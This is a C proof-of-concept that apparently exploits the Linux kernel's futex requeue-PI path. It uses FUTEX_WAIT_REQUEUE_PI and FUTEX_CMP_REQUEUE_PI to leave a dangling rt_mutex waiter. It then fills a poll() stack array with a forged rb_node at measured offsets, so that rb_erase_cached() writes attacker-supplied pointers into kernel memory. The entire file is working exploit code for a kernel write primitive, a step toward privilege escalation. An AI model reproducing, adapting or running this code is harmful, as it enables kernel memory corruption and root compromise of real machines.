/* Drive rt_mutex_dequeue_pi() -> rb_erase_cached() on a poll-stamped node.
 *
 * Layout (measured, T-stack absolute offsets):
 *   poll stack array : 0x3b28 .. 0x3c18   -> payload idx 0x00..0xef
 *   waiter base      : 0x3bf0             -> idx 0xc8  = fds[25]
 *   waiter->pi_tree  : 0x3c08             -> idx 0xe0  = fds[28]
 *
 * struct rb_node = { unsigned long __rb_parent_color; rb_node *rb_right; rb_node *rb_left; }
 *
 * To make rb_erase_cached() run we need RB_EMPTY_NODE(node) == false, i.e.
 * node->__rb_parent_color != (unsigned long)node.  Then a node with one child
 * performs parent->rb_right = child, which is our write.
 *
 * This run only aims to *take the path*: parent_color points at a scratch
 * kernel address we can read back with kallsyms-relative arithmetic later.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_back, g_release;
static uint64_t g_parent, g_right, g_left;

#define WAITER_IDX 0xc8

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    g_back = 1;

    /* ONE syscall.  Fill the poll array so that the bytes landing at
     * waiter+0x18 form the rb_node we want. */
    struct pollfd fds[30];
    memset(fds, 0, sizeof fds);

    uint8_t *base = (uint8_t *)fds;
    /* node @ waiter+0x18  ==  payload idx 0xc8+0x18 = 0xe0 */
    *(uint64_t *)(base + 0xe0) = g_parent;   /* __rb_parent_color */
    *(uint64_t *)(base + 0xe8) = g_right;    /* rb_right */

    poll(fds, 30, 0);

    while (!g_release)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    g_parent = (argc > 1) ? strtoull(argv[1], NULL, 0) : 0xdead0000dead0000ULL;
    g_right  = (argc > 2) ? strtoull(argv[2], NULL, 0) : 0xbeef0000beef0000ULL;

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;
    printf("[rb] parent_color=%#llx rb_right=%#llx\n",
           (unsigned long long)g_parent, (unsigned long long)g_right);

    pthread_t t, o;
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[rb] requeue=%ld errno=%d\n", r, errno);
    for (int i = 0; i < 400 && !g_back; i++)
        usleep(5000);
    printf("[rb] T back=%d\n", g_back);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[rb] SURVIVED\n");
    fflush(stdout);
    g_release = 1;
    return 0;
}
